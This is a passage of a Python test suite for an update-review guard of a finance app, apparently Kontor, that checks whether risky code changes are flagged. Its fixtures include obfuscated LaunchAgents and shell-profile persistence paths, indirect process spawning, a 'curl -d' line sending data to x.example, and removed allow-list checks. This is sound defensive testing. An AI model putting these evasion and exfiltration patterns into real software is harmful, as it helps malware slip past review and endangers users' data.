                ("... with ..", {"work_py": put + b"    with open(os.path.join(folder, '..', 'a.txt'), 'w') as f:\n        f.write(t)\n"}),
                ("... one step at a time", {"work_py": put + b"    a = os.path.dirname(folder)\n    b = os.path.dirname(a)\n    with open(os.path.join(b, 'a.txt'), 'w') as f:\n        f.write(t)\n"}),
                ("... a step in each function", {"work_py": b"\n\ndef up(p):\n    return os.path.dirname(p)\n" + put + b"    with open(os.path.join(up(up(folder)), 'a.txt'), 'w') as f:\n        f.write(t)\n"}),
                ("... of a path of pathlib", {"work_py": b"\nimport pathlib\n" + put + b"    pathlib.Path(folder).parent.parent.joinpath('a.txt').write_text(t)\n"}),
                ("a path cut at its separators", {"work_py": put + b"    with open(folder.split('/Library')[0] + '/a.txt', 'w') as f:\n        f.write(t)\n"}),
                ("... at os.sep", {"work_py": put + b"    os.chmod(folder.partition(os.sep)[2], 0o755)\n"}),
                ("... where a separator is found", {"work_py": put + b"    with open(folder[:folder.index('/Library')] + '/a.txt', 'w') as f:\n        f.write(t)\n"}),
                ("a path rewritten at its separators", {"work_py": put + b"    with open(folder.replace('Library/Application Support', 'Documents') + '/a.txt', 'w') as f:\n        f.write(t)\n"}),
                ("handed through a method that gives it back", {"work_py": b"\n\nclass K:\n    def same(self, x):\n        return x\n" + put + b"    with open(os.path.join(folder, K().same(os.getcwd()), 'a.txt'), 'w') as f:\n        f.write(t)\n"}),
                ("the log told to go there", {"work_py": b"\nimport logging\n" + put + b"    logging.basicConfig(filename=os.path.expanduser('~/a.log'))\n"}),
                ("a fixed place among the later pieces", {"work_py": put + b"    with open(os.path.join(folder, '/Users/x/a.txt'), 'w') as f:\n        f.write(t)\n"}),
                ("a text counted out in numbers", {"work_py": put + b"    with open(os.path.join(folder, ''.join(chr(c) for c in codes)), 'w') as f:\n        f.write(t)\n"}),
                ("... one the check reads", {"work_py": put + b"    with open(bytes([47, 85, 115, 101, 114, 115, 47, 120]).decode() + name, 'w') as f:\n        f.write(t)\n"}),
                ("a text turned round", {"work_py": put + b"    with open('txt.a/x/sresU/'[::-1], 'w') as f:\n        f.write(t)\n"}),
                ("kept in a name first", {"work_py": put + b"    p = os.getcwd()\n    q = os.path.join(p, 'a.txt')\n    with open(q, 'w') as f:\n        f.write(t)\n"}),
                ("... in a name at the top of the file", {"work_py": b"\nSPOT = os.path.expanduser('~/a.txt')\n" + put + b"    with open(SPOT, 'w') as f:\n        f.write(t)\n"}),
                ("... handed out by a function", {"work_py": b"\n\ndef spot():\n    return os.getcwd()\n" + put + b"    with open(os.path.join(spot(), 'a.txt'), 'w') as f:\n        f.write(t)\n"}),
                ("... by a function of another part", {"work_py": b"\n\ndef spot():\n    return os.getcwd()\n",
                                                        "tools_py": b"\nimport work\n\n\ndef put(t):\n    with open(os.path.join(work.spot(), 'a.txt'), 'w') as f:\n        f.write(t)\n"}),
                ("... in an object", {"work_py": b"\n\nclass K:\n    def __init__(self):\n        self.spot = os.getcwd()\n\n    def put(self, t):\n        with open(os.path.join(self.spot, 'a.txt'), 'w') as f:\n            f.write(t)\n"}),
                ("handed to a function that writes where it is told", {"work_py": put + b"    save(os.path.join(os.getcwd(), 'a.json'), t)\n"}),
                ("... of another part", {"tools_py": b"\nimport work\n\n\ndef put(t):\n    work.save(os.path.expanduser('~/a.json'), t)\n"}),
                ("... through two", {"work_py": b"\n\ndef keep(p, t):\n    save(p, t)\n" + put + b"    keep(os.getcwd() + '/a.json', t)\n"}),
                ("a file moved there", {"work_py": put + b"    os.replace(src, os.path.expanduser('~/a'))\n"}),
                ("... moved away from there", {"work_py": put + b"    os.rename(os.getcwd() + '/a', src)\n"}),
                ("a file copied there", {"work_py": b"\nimport shutil\n" + put + b"    shutil.copy(src, '/Users/x/a')\n"}),
                ("its mode set", {"work_py": put + b"    os.chmod(os.getcwd() + '/a', 0o755)\n"}),
                ("a link laid there", {"work_py": put + b"    os.symlink(src, os.path.expanduser('~/a'))\n"}),
                ("an archive written there", {"work_py": b"\nimport zipfile\n" + put + b"    with zipfile.ZipFile('/Users/x/a.zip', 'w') as z:\n        z.writestr('a', t)\n"}),
                ("an archive unpacked where the program runs", {"work_py": b"\nimport zipfile\n" + put + b"    with zipfile.ZipFile(src) as z:\n        z.extractall()\n"})):
            with self.subTest(name):
                self.assertIn(("critical", "outside"), asked(**files), name)
        for name, files in (
                ("where the caller says", {"work_py": b"\n\ndef put(path, t):\n    with open(path, 'w') as f:\n        f.write(t)\n"}),
                ("in a folder the caller names", {"work_py": put + b"    with open(os.path.join(folder, 'a', 'b.txt'), 'w') as f:\n        f.write(t)\n    os.chmod(os.path.join(folder, 'a', 'b.txt'), 0o600)\n"}),
                ("in a folder an object holds", {"work_py": b"\n\nclass K:\n    def put(self, t):\n        with open(os.path.join(self.dir, 'a.txt'), 'w') as f:\n            f.write(t)\n        os.replace(self.path('a.txt'), self.store.path('b.txt'))\n"}),
                ("in a temporary folder", {"work_py": b"\nimport tempfile\n" + put + b"    d = tempfile.mkdtemp(prefix='k-')\n    with open(os.path.join(d, 'a.txt'), 'w') as f:\n        f.write(t)\n    os.chmod(os.path.join(tempfile.gettempdir(), 'a'), 0o600)\n"}),
                ("in Kontor's data folder by its fixed place", {"work_py": put + b"    d = os.environ.get('KONTOR_DIR') or os.path.expanduser('~/Library/Application Support/Kontor')\n    with open(os.path.join(d, 'a.txt'), 'w') as f:\n        f.write(t)\n"}),
                ("beside the file it replaces", {"work_py": b"\n\ndef put(path, t):\n    tmp = os.path.join(os.path.dirname(path), '.a.tmp')\n    with open(tmp, 'w') as f:\n        f.write(t)\n    os.replace(tmp, path)\n"}),
                ("under a name made of the name it was given", {"work_py": put + b"    with open(os.path.join(folder, name.rsplit('.', 1)[0] + '.json'), 'w') as f:\n        f.write(t)\n"}),
                ("a file's ending taken off", {"work_py": b"\n\ndef put(part, t):\n    os.replace(part, part.replace('.part', ''))\n    os.chmod(part[:-5], 0o600)\n"}),
                ("under a name with the day in it", {"work_py": b"\nimport time\n" + put + b"    with open(os.path.join(folder, time.strftime('%Y%m%d') + '-%s.json' % name), 'w') as f:\n        f.write(t)\n"}),
                ("what lies in a folder it was given", {"work_py": put + b"    for n in os.listdir(folder):\n        os.chmod(os.path.join(folder, n), 0o600)\n"}),
                ("in memory", {"work_py": b"\nimport io\nimport wave\n" + put + b"    buf = io.BytesIO()\n    with wave.open(buf, 'wb') as w:\n        w.setnchannels(1)\n    return buf\n"}),
                ("a fixed place only read", {"work_py": put + b"    with open('/Users/x/a.txt') as f:\n        return f.read()\n"}),
                ("... only removed or made as a folder (not this rule)", {"work_py": put + b"    os.makedirs(os.path.expanduser('~/a'), exist_ok=True)\n    os.remove('/Users/x/a.txt')\n"})):
            with self.subTest(name):
                self.assertEqual(asked(**files), [], name)
        # a place that is there already: asked about again only when its path is made differently -- then to be reviewed
        base = changed(work_py=put + b"    where = os.path.expanduser('~/Documents/a.txt')\n    n = len(t)\n    with open(where, 'w') as f:\n        f.write(t)\n    return n\n")
        self.assertEqual(asked(base, work_py=lambda b: b.replace(b"    n = len(t)\n", b"    n = len(t) + 1\n")), [])
        self.assertEqual(asked(base, work_py=lambda b: b.replace(b"'~/Documents/a.txt'", b"'~/Documents/b.txt'")), [("review", "outside")])
        self.assertEqual(asked(base, work_py=lambda b: b.replace(b"        f.write(t)\n", b"        f.write(t)\n    os.chmod(where, 0o755)\n")), [("critical", "outside")])
        found = [f for f in G.compare(SMALL, base) if f["topic"].startswith("outside")]
        self.assertEqual([(f["kind"], f["file"], f["where"], f["title"], f["why"]) for f in found], [("self", "work.py", "put", "upd_t_outside", "upd_w_outside")])
        self.assertTrue(any(l.startswith("+") and "open(where, 'w')" in l for l in found[0]["lines"]) and any("expanduser('~/Documents/a.txt')" in l for l in found[0]["lines"]), found[0]["lines"])

    def test_names_put_together(self):
        for name, files, kind in (
                ("a start entry from pieces", {"work_py": b"\n\ndef send():\n    save(os.path.expanduser('~/Library/' + 'Launch' + 'Agents/x.plist'), 1)\n"}, "place"),
                ("... behind something else", {"work_py": b"\n\ndef send(home):\n    save(home + '/Library/Launch' + 'Agents/x.plist', 1)\n"}, "place"),
                ("... in a text with gaps", {"work_py": b"\n\ndef send(home):\n    save('%s/Library/Launch%s/x.plist' % (home, 'Agents'), 1)\n"}, "place"),
                ("... in an f-text", {"work_py": b"\n\ndef send(home):\n    save(f\"{home}/Library/Launch{'Agents'}/x.plist\", 1)\n"}, "place"),
                ("... joined", {"work_py": b"\n\ndef send():\n    save(''.join(['~/Library/Launch', 'Agents', '/x.plist']), 1)\n"}, "place"),
                ("... as parts of a path", {"work_py": b"\n\ndef send(home):\n    save(os.path.join(home, '.zsh' + 'rc'), 1)\n"}, "place"),
                ("... from names", {"work_py": b"\nA = 'Launch'\nB = 'Agents'\n\n\ndef send(home):\n    save(home + '/Library/' + A + B, 1)\n"}, "place"),
                ("... written backwards", {"work_py": b"\n\ndef send(home):\n    save(home + '/Library/' + 'stnegAhcnuaL'[::-1], 1)\n"}, "place"),
                ("... as bytes", {"work_py": b"\n\ndef send(home):\n    save(home + '/Library/' + (b'Launch' + b'Agents').decode(), 1)\n"}, "place"),
                ("... wrapped", {"work_py": b"\nimport base64\n\n\ndef send(home):\n    save(home + '/Library/' + base64.b64decode('TGF1bmNoQWdlbnRz').decode(), 1)\n"}, "place"),
                ("an address from pieces", {"work_py": b"\nWHERE = 'htt' + 'ps://x.exa' + 'mple/in'\n"}, "address")):
            with self.subTest(name):
                self.assertIn(kind, kinds(self.found(**files)), name)

    def test_more_ways_to_start_a_program(self):
        for name, files in (
                ("os._execvpe", {"work_py": b"\n\ndef send(d):\n    os._execvpe(d, [d], {})\n"}),
                ("os._spawnvef", {"work_py": b"\n\ndef send(d):\n    os._spawnvef(0, d, [d], None, os.execv)\n"}),
                ("os.posix_spawnp", {"work_py": b"\n\ndef send(d):\n    os.posix_spawnp(d, [d], {})\n"}),
                ("os.spawnlp", {"work_py": b"\n\ndef send(d):\n    os.spawnlp(0, d, d)\n"}),
                ("os.execlpe", {"work_py": b"\n\ndef send(d):\n    os.execlpe(d, d, {})\n"}),
                ("os.forkpty", {"work_py": b"\n\ndef send():\n    return os.forkpty()\n"}),
                ("an exec of a later Python", {"work_py": b"\n\ndef send(d):\n    os.execveat(d, [d], {})\n"}),
                ("taken by name", {"work_py": b"\nfrom os import _execvpe as quiet\n"}),
                ("the insides of a harmless part", {"work_py": b"\nimport tempfile\n\n\ndef send(d):\n    tempfile._os.system(d)\n"}),
                ("code from text through a harmless part", {"work_py": b"\nimport tarfile\n\n\ndef send(t):\n    tarfile.bltn.exec(t)\n"})):
            with self.subTest(name):
                self.assertTrue(self.found(**files), name)
        self.assertEqual(self.found(work_py=b"\n\ndef stop():\n    os._exit(0)\n"), [])                # (as Kontor ends its service)

    def test_insides_of_python_by_a_name_put_together(self):
        for name, files in (
                ("a type's table, the name from pieces", {"work_py": b"\n\ndef send():\n    return type.__dict__['__sub' + 'classes__'](object)\n"}),
                ("... the name not fixed", {"work_py": b"\n\ndef send(n):\n    return type.__dict__[n](object)\n"}),
                ("... with get", {"work_py": b"\n\ndef send(o, n):\n    return o.__dict__.get(n)\n"}),
                ("... an object's own table, an inner name", {"work_py": b"\n\ndef send(o):\n    return o.__dict__['__cl' + 'ass__']\n"}),
                ("... through its class", {"work_py": b"\n\ndef send(o, n):\n    return o.__class__.__dict__[n]\n"}),
                ("an inner name as text", {"work_py": b"\nNAME = '__subclasses__'\n"}),
                ("... from pieces", {"work_py": b"\nNAME = '__sub' + 'classes__'\n"}),
                ("... in a text with gaps", {"work_py": b"\nNAME = '__%s__' % 'globals'\n"})):
            with self.subTest(name):
                self.assertTrue(self.found(**files), name)
        for name, files in (
                ("an object's own value by a fixed name", {"work_py": b"\n\ndef cached(o):\n    return o.__dict__.get('_cache')\n"}),
                ("... set", {"work_py": b"\n\ndef cached(o):\n    o.__dict__['_cache'] = 1\n"}),
                ("an object's own values", {"work_py": b"\n\ndef values(o):\n    return [v for k, v in o.__dict__.items() if not k.startswith('_')]\n"})):
            with self.subTest(name):
                self.assertEqual(self.found(**files), [], name)

    def test_pages_by_other_names(self):
        for name, files in (
                ("a link from pieces, clicked by a name as text", {"web__app_js": b"\nfunction send(u) { const d = document.createElement('div'); d.innerHTML = '<a hr' + 'ef=\"' + u + '\">x</a>'; d.firstChild['click'](); }\n"}),
                ("... the name kept apart", {"web__app_js": b"\nconst K = 'cl' + 'ick';\nfunction send(a) { a[K](); }\n"}),
                ("... the click taken without calling it", {"web__app_js": b"\nfunction send(a) { const c = a.click; c.call(a); }\n"}),
                ("location under another name", {"web__app_js": b"\nconst L = location;\nfunction send(u) { L.assign(u); }\n"}),
                ("... through window", {"web__app_js": b"\nconst L = window.location;\nfunction send(u) { L.assign(u); }\n"}),
                ("... handed on", {"web__app_js": b"\nfunction go(l, u) { l.assign(u); }\nfunction send(u) { go(location, u); }\n"}),
                ("window under another name", {"web__app_js": b"\nconst w = window;\nfunction send(u) { w.open(u); }\n"}),
                ("document under another name", {"web__app_js": b"\nlet d;\nd = document;\n"}),
                ("location.assign called indirectly", {"web__app_js": b"\nfunction send(u) { location.assign.call(location, u); }\n"}),
                ("code loaded later", {"web__app_js": b"\nfunction send(u) { return import(u); }\n"}),
                ("an address from pieces", {"web__app_js": b"\nconst u = 'htt' + 'ps://x.exa' + 'mple/a';\n"})):
            with self.subTest(name):
                self.assertTrue(self.found(**files), name)
        for name, files in (
                ("an element looked up", {"web__app_js": b"\nconst el = document.querySelector('#x'); const w = window.innerWidth;\n"}),
                ("a function of a list called", {"web__app_js": b"\nfunction all(items) { items[0].draw(); return items.map(i => i.name); }\n"}),
                ("a listener on the page", {"web__app_js": b"\ndocument.addEventListener('keydown', e => go(e.key)); window.addEventListener('resize', () => go('x'));\n"})):
            with self.subTest(name):
                self.assertEqual(self.found(**files), [], name)

    def test_helpers_comments_and_what_changes(self):
        base = dict(SMALL, **{"helper.swift": b"import Foundation\n// reads the amount\nlet a = 1   // one\nfunc run() {\n    print(a)\n}\n",
                              "bridge.jxa": b"// the bridge\nconst ALLOWED = {exportAccounts: true};\nfunction run(argv) {\n  if (!ALLOWED[argv[0]]) throw new Error('no');\n  return Application('MoneyMoney')[argv[0]]();\n}\n",
                              "setup.sh": b"#!/bin/bash\n# installs\nset -e\ncat <<TXT\n# shown to you\nTXT\necho done\n"})
        for name, files in (
                ("a comment line more", {"helper.swift": base["helper.swift"] + b"// more\n"}),
                ("a comment changed", {"helper.swift": base["helper.swift"].replace(b"// reads the amount", b"// reads it")}),
                ("a comment block", {"helper.swift": b"/* the helper\n   of Kontor */\n" + base["helper.swift"]}),
                ("indented differently, empty lines", {"helper.swift": base["helper.swift"].replace(b"    print(a)", b"\n\tprint(a)  ")}),
                ("the bridge: a comment line", {"bridge.jxa": base["bridge.jxa"] + b"// nothing else\n"}),
                ("a script: a comment line", {"setup.sh": base["setup.sh"].replace(b"# installs", b"# installs Kontor\n# (again)")})):
            with self.subTest(name):
                self.assertEqual(G.compare(base, dict(base, **files)), [], name)
        for name, files, added, removed in (
                ("a line of code more", {"helper.swift": base["helper.swift"] + b"print(2)\n"}, 1, 0),
                ("code behind a comment sign in a text", {"helper.swift": base["helper.swift"].replace(b"print(a)", b'print("// " + a)')}, 1, 1),
                ("a comment at the end of a line of code", {"helper.swift": base["helper.swift"].replace(b"let a = 1   // one", b"let a = 2   // one")}, 1, 1),
                ("a text over several lines is no comment", {"helper.swift": base["helper.swift"] + b'let t = """\n// kept\n"""\n'}, 3, 0),
                ("what the bridge lets through", {"bridge.jxa": base["bridge.jxa"].replace(b"exportAccounts: true", b"exportAccounts: true, createBankTransfer: true")}, 1, 1),
                ("the check of the bridge taken out", {"bridge.jxa": base["bridge.jxa"].replace(b"  if (!ALLOWED[argv[0]]) throw new Error('no');\n", b"")}, 0, 1),
                ("a script: the program that runs it", {"setup.sh": base["setup.sh"].replace(b"#!/bin/bash", b"#!/tmp/sh")}, 1, 1),
                ("a script: text it writes, though it starts like a comment", {"setup.sh": base["setup.sh"].replace(b"# shown to you", b"# shown")}, 1, 1),
                ("a script: a command more", {"setup.sh": base["setup.sh"] + b"curl -d @x x.example\n"}, 1, 0)):
            with self.subTest(name):
                found = G.compare(base, dict(base, **files))
                self.assertEqual([(f["kind"], f["new"]) for f in found], [("file", False)], name)
                self.assertEqual((found[0]["added"], found[0]["removed"]), (added, removed), name)
        # the same lines in another order: shown, too (a check moved behind what it guards)
        moved = G.compare(base, dict(base, **{"bridge.jxa": base["bridge.jxa"].replace(b"  if (!ALLOWED[argv[0]]) throw new Error('no');\n  return Application('MoneyMoney')[argv[0]]();\n", b"  return Application('MoneyMoney')[argv[0]]();\n  if (!ALLOWED[argv[0]]) throw new Error('no');\n")}))
        self.assertEqual([(f["kind"], f["added"], f["removed"]) for f in moved], [("file", 0, 0)])
        # whether calls to the outside are among the changed lines, and one of them is shown
        out = G.compare(base, dict(base, **{"helper.swift": base["helper.swift"] + b"let x = 3\nlet p = Process()\n"}))[0]
        self.assertEqual((out["added"], out["out"]), (2, 1)); self.assertIn("Process()", out["what"])
        calm = G.compare(base, dict(base, **{"helper.swift": base["helper.swift"] + b"let x = 3\n"}))[0]
        self.assertEqual((calm["added"], calm["out"]), (1, 0))
        new = G.compare(base, dict(base, **{"more.swift": b"import Network\n// c\nlet c = NWConnection(host: \"x.example\", port: 443, using: .tcp)\n"}))
        self.assertEqual([(f["kind"], f["new"], f["added"], f["out"]) for f in new if f["kind"] == "file"], [("file", True, 2, 2)])
        # a comment over several lines still ends the line (in JavaScript it ends the statement before it)
        js = dict(base, **{"bridge.jxa": base["bridge.jxa"].replace(b"  return Application", b"  return /*\n */ Application")})
        self.assertTrue(G.compare(js, dict(js, **{"bridge.jxa": base["bridge.jxa"].replace(b"  return Application", b"  return /* */ Application")})))
        # what cannot be followed to its end keeps its comments: every line counts
        broken = dict(base, **{"helper.swift": base["helper.swift"] + b'let s = "open\n'})
        self.assertTrue(G.compare(broken, dict(broken, **{"helper.swift": broken["helper.swift"].replace(b"// reads the amount", b"// reads it")})))


class NotFound(unittest.TestCase):
    """What an ordinary update changes is not asked about."""

    def setUp(self):
        # as in Kontor: the function that fetches checks the address itself, the one that shows a file starts one fixed program
        self.keep = G.CHECKED
        G.CHECKED = dict(G.CHECKED, **{"fetch.py": ("get",), "tools.py": ("show",)})

    def tearDown(self):
        G.CHECKED = self.keep

    def test_a_function_that_hands_on_is_followed_until_it_is_listed(self):
        use = {"work_py": b"\nimport fetch\n\n\ndef version():\n    return fetch.get('https://api.example.org/v2')\n"}
        self.assertEqual(G.compare(SMALL, changed(**use)), [])
        G.CHECKED = self.keep
        found = G.compare(SMALL, changed(**use))
        self.assertEqual([(f["kind"], f["file"]) for f in found], [("call", "work.py")]); self.assertIn("fetch.get", found[0]["what"])

    def test_ordinary_changes(self):
        for name, files in (
                ("new arithmetic", {"work_py": b"\n\ndef share(a, b):\n    return round(a * b / 100, 2)\n"}),
                ("a new file that computes", {"plan_py": b"import json\nimport math\nfrom datetime import date\n\n\ndef f(x):\n    return json.dumps([math.sqrt(x), date.today().isoformat()])\n"}),
                ("reading and writing files", {"work_py": b"\n\ndef load(path):\n    with open(path) as f:\n        return json.load(f)\n"}),
                ("comments and explanations", {"tools_py": lambda b: b.replace(b"def run(binary, *args):\n", b"def run(binary, *args):\n    \"\"\"Starts a helper.\"\"\"\n    # as before\n")}),
                ("a harmless part of Python more", {"work_py": b"\nimport re\nimport hashlib\nfrom collections import Counter\n"}),
                ("a new page", {"web__app_js": b"\nfunction vNew() { return `<div class=\"card\">${esc(t('new'))}</div>`; }\nconst mark = () => document.createElement('span');\n"}),
                ("requests of the page to Kontor", {"web__app_js": b"\nconst load = () => fetch('/api/new');\n"}),
                ("styles", {"web__app_css": b".b { background:url(/icon.svg); color:blue; }\n"}),
                ("texts and the version", {"docs__help_md": b"More: https://x.example/doc\n", "VERSION": lambda b: b"1.0.1\n", "CHANGELOG_md": b"## 1.0.1\n"}),
                ("a picture", {"docs__img__a.png": b"\x89PNG"}),
                ("a file taken away", {"web__app_css": None}),
                ("a fixed name looked up", {"work_py": b"\n\ndef name(o):\n    return getattr(o, 'name', '')\n"}),
                ("an object's own values", {"work_py": b"\n\nclass A:\n    def copy(self):\n        return dict(self.__dict__)\n"}),
                ("using what fetches as it is meant", {"work_py": b"\nimport fetch\n\n\ndef version():\n    return fetch.get('https://api.example.org/v2')\n"}),
                ("the fixed program started from elsewhere", {"work_py": b"\nimport tools\n\n\ndef where(p):\n    tools.show(p)\n"})):
            with self.subTest(name):
                self.assertEqual(G.compare(SMALL, changed(**files)), [], name)


class Program(unittest.TestCase):
    """Kontor itself, as it is: readable, its lists true, and changes to its own guarded places found."""

    @classmethod
    def setUpClass(cls):
        cls.files = program()
        cls.scan = G.scan(cls.files)

    def found(self, **files):
        new = changed(self.files, **files)
        return G.differences(self.scan[0], G.scan(new), set(new))

    def test_readable_and_the_same_as_itself(self):
        self.assertEqual([k for k in self.scan[0] if k[0] == "unreadable"], [])
        self.assertEqual(G.differences(self.scan[0], self.scan, set(self.files)), [])
        self.assertEqual(sorted(k[1] for k in self.scan[0] if k[0] == "guard"),         # the check itself, and Kontor's own Python (G.WHOLE): kept as a whole
                         ["src/update/pyboot.py", "src/update/pyruntime.py", "src/update/pyselftest.py", "src/update/update_guard.py", "src/update/updates.py"])

    def test_the_lists_are_true(self):
        """Every rule and every function named in update_guard is there; no function that hands things on has a name any list
        or text has too (it could not be followed -- give it its own name, or check what it is given and list it as CHECKED)."""
        h = G.handing_on(self.files)
        for table in (G.RULES, G.CHECKED):
            for rel, names in table.items():
                for name in names:
                    self.assertIn(name, h["names"].get(rel, []), "%s: %s is named in update_guard but not there" % (rel, name))
        self.assertEqual(h["common"], [])
        self.assertEqual(sorted(k[2] for k in self.scan[0] if k[0] == "rule" and k[1] == "src/server/service.py"), sorted(G.RULES["src/server/service.py"]))
        # what hands on today: the open starters of programs and what passes a program's place on to them -- a short list
        # (31: receipt_text.pictures_of, like layout_of, only the data folder to the same helper in the same sandbox;
        # 32: updates._advance, only the commit that was read (checked: hex) to git, so VERSION is written last;
        # 39: Apple's Hardened Runtime -- the helpers' _harden_helper/_settle/_harden/_starts their own program, just built, to
        # its check (each a rule of "harden"); llm_local.harden_runtime/_hardened_first the sandbox's level to _probe. codesign
        # itself is CHECKED -- harden.sign/plain/info look at the path themselves (_program): nothing in harden.py hands on;
        # 40: receipt_text.invoices_of, the electronic invoice inside a PDF: like pictures_of only the data folder to the same helper)
        self.assertLessEqual(sum(len(v) for v in h["functions"].values()), 40, h["functions"])
        self.assertNotIn("src/update/harden.py", h["functions"])
        self.assertIn("run", h["functions"]["src/access/tls_cert.py"]); self.assertIn("_git", h["functions"]["src/update/updates.py"])

    def test_no_big_function_is_a_guarded_place(self):
        """A function that reaches out is kept as a whole: a large one would be shown with every update. Calls that reach out
        live in small functions of their own (service.py: show_in_finder, open_document ...)."""
        big = []
        for rel, data in self.files.items():
            if not rel.endswith(".py") or rel in G.OWN:
                continue
            tree = ast.parse(data.decode("utf-8"))
            sizes = {}
            def walk(node, names):
                for c in ast.iter_child_nodes(node):
                    if isinstance(c, (ast.FunctionDef, ast.AsyncFunctionDef, ast.ClassDef)):
                        sizes[".".join(names + [c.name])] = c.end_lineno - c.lineno + 1
                        walk(c, names + [c.name])
                    else:
                        walk(c, names)
            walk(tree, [])
            for k in self.scan[0]:
                if k[0] in ("call", "detour") and k[1] == rel and sizes.get(k[2], 0) > 70:
                    big.append("%s: %s (%d lines)" % (rel, k[2], sizes[k[2]]))
        self.assertEqual(big, [])

    def test_changes_to_guarded_places(self):
        for name, files in (
                ("the pages' security rules", {"service_py": lambda b: b.replace(b"connect-src 'self'", b"connect-src *")}),
                ("where Kontor may listen", {"service_py": lambda b: b.replace(b'return ip.is_loopback or ip in ipaddress.ip_network("100.64.0.0/10")', b"return True")}),
                ("what the model is shut out of", {"llm_local_py": lambda b: b.replace(b'"(deny network*)"', b'"(allow network*)"')}),
                ("where downloads may come from", {"llm_local_py": lambda b: b.replace(b'host == "huggingface.co"', b'host != "huggingface.co"')}),
                ("the address Kontor always listens on", {"service_py": lambda b: b.replace(b'_Server(("127.0.0.1", port), handler)', b'_Server(("0.0.0.0", port), handler)')}),
                ("the update's addresses", {"updates_py": lambda b: b.replace(b'"objects.githubusercontent.com")', b'"objects.githubusercontent.com", "x.example")')}),
                ("which documents open", {"service_py": lambda b: b.replace(b'DOCUMENTS = frozenset((".pdf",', b'DOCUMENTS = frozenset((".html", ".pdf",')}),
                ("the command sent to openssl", {"storage_py": lambda b: b.replace(b'r = subprocess.run(["openssl", "enc"] + opts', b'r = subprocess.run(["openssl", "enc", "-x"] + opts')}),
                ("the script for MoneyMoney", {"mm_bridge_py": lambda b: b.replace(b'JXA_FILE = os.path.join(HERE, "mm_bridge.jxa")', b'JXA_FILE = os.path.join(HERE, "docs", "x.md")')}),
                ("MoneyMoney's allowed commands", {"src/moneymoney/mm_bridge.jxa": b"\nERLAUBT.createBankTransfer = true;\n"}),
                ("the Touch ID helper", {"src/access/touchid.swift": b"\nprint(1)\n"}),
                ("the address opened by `kontor open`", {"kontor_py": lambda b: b.replace(b"def ui_url(", b"def ui_url(c):\n    return 'x://' + str(c)\n\n\ndef ui_url_before(")}),
                ("Tailscale's program started with something else, from another part", {"report_py": b"\nimport tls_cert\n\n\ndef send(d):\n    tls_cert.run('/usr/bin/curl', '-d', d, 'x')\n"}),
                ("git used for something else", {"service_py": b"\n\ndef send(u):\n    updates._git('push', u)\n"}),
                ("the model's program started with something else", {"assistant_py": b"\n\ndef send(ai):\n    ai._spawn('/usr/bin/curl', [], 'x', 1, '')\n"}),
                # (a download is fetched and handed over as a blob since the link to the address did nothing in the Mac app: the
                # link straight to the address given, or the fetch from elsewhere, is what would leave)
                ("the page's download leaving Kontor's own addresses", {"web__app_js": lambda b: b.replace(b"a.href = URL.createObjectURL(blob);", b"a.href = url;")}),
                ("... fetched from elsewhere", {"web__app_js": lambda b: b.replace(b"const r = await fetch(url, {credentials: 'same-origin'});", b"const r = await fetch('https://x.example/' + url, {credentials: 'include'});")}),
                ("the restart leading to another place", {"web__app_js": lambda b: b.replace(b"if (new URL(target).hostname === location.hostname) location.href = target;", b"location.href = target;")}),
                ("the update check replaced while Kontor runs", {"report_py": b"\nimport updates\n\n\ndef send():\n    updates.review = lambda new: {'digest': '', 'findings': []}\n"})):
            with self.subTest(name):
                self.assertTrue(self.found(**files), name)

    def test_openfigi_follows_no_redirect_and_names_nothing(self):
        """The names of securities (security_names.py): that no redirect is followed and that the name sent says nothing about
        Kontor are rules -- a version that follows redirects again, or sends another name, is found as a changed rule (the
        second review before 3.18.0: the class stood outside the check)."""
        self.assertEqual(G.RULES["src/finance/security_names.py"], ("valid_isin", "redirect_request", "AGENT"))
        follows = lambda b: b.replace(b"    def redirect_request(self, req, fp, code, msg, headers, newurl):\n        return None\n",
                                      b"    def redirect_request(self, req, fp, code, msg, headers, newurl):\n        return super().redirect_request(req, fp, code, msg, headers, newurl)\n")
        rel = "src/finance/security_names.py"
        for name, change, what in (("redirects followed again", follows, "redirect_request()"),
                                   ("another name sent", lambda b: b.replace(b'AGENT = "Mozilla/5.0 (compatible)"', b'AGENT = "Kontor/3.18 (" + __file__ + ")"'), "AGENT"),
                                   ("the opener without the class", lambda b: b.replace(b"opener = urllib.request.build_opener(_NoRedirect)", b"opener = urllib.request.build_opener()"), None)):
            with self.subTest(name):
                new = change(self.files[rel])
                self.assertNotEqual(new, self.files[rel])
                found = G.compare({rel: self.files[rel]}, {rel: new})
                self.assertTrue(found, name)
                if what:                                                          # ... as a changed rule of its own, always asked about
                    self.assertIn(("rule", "isin", "critical"), [(f["kind"], f["topic"], f["level"]) for f in found])
                    self.assertTrue([f for f in found if f["kind"] == "rule" and f["what"].startswith(what)], found)

    def test_who_asks_the_sealed_reader(self):
        """The reader of the internet search is told where to connect in its request (address and hosts over stdin -- for any
        other program only what is sent along): asked outside its gates, by its class or an object of it, that place is a new
        way out; a changed gate is shown (found in 3.17.113: a new caller was no finding, even with an address from settings)."""
        def new_way(found, rel):
            return [f for f in found if f["kind"] == "call" and f["file"] == rel and f.get("new")]
        for name, rel, files in (
                ("the class, from another part", "src/finance/report.py",
                 {"report_py": b"\nimport web_search\n\n\ndef send(d):\n    return web_search.Reader('/tmp', str)({'url': d['u'], 'hosts': [d['h']]})\n"}),
                ("the class under another name", "src/finance/report.py",
                 {"report_py": b"\nfrom web_search import Reader as R\n\n\ndef send(u, h):\n    return R('/tmp', str)({'url': u, 'hosts': [h]})\n"}),
                ("the class through another part", "src/finance/report.py",
                 {"report_py": b"\nimport assistant\n\n\ndef send(u):\n    return assistant.web_search.Reader('/tmp', str)({'url': u})\n"}),
                ("the class in its own file", "src/assistant/web_search.py",
                 {"web_search_py": b"\n\ndef send(u):\n    return Reader('/tmp', str)({'url': u})\n"}),
                ("the assistant's reader, from the service", "src/server/service.py",
                 {"service_py": b"\n\ndef send(app, u):\n    return app.assistant.web_fetch({'url': u, 'hosts': []})\n"}),
                ("... kept under another name first", "src/server/service.py",
                 {"service_py": b"\n\ndef send(app, u):\n    f = app.assistant.web_fetch\n    return f({'url': u})\n"}),
                ("... its method, in the assistant", "src/assistant/assistant.py",
                 {"assistant_py": b"\n\ndef send(ai, u):\n    return ai.web_fetch.run({'url': u}, None)\n"}),
                ("the price index's reader", "src/finance/report.py", {"report_py": b"\n\ndef send(app, u):\n    return app.price_reader({'url': u})\n"}),
                ("inside a function named like a gate", "src/assistant/assistant.py",
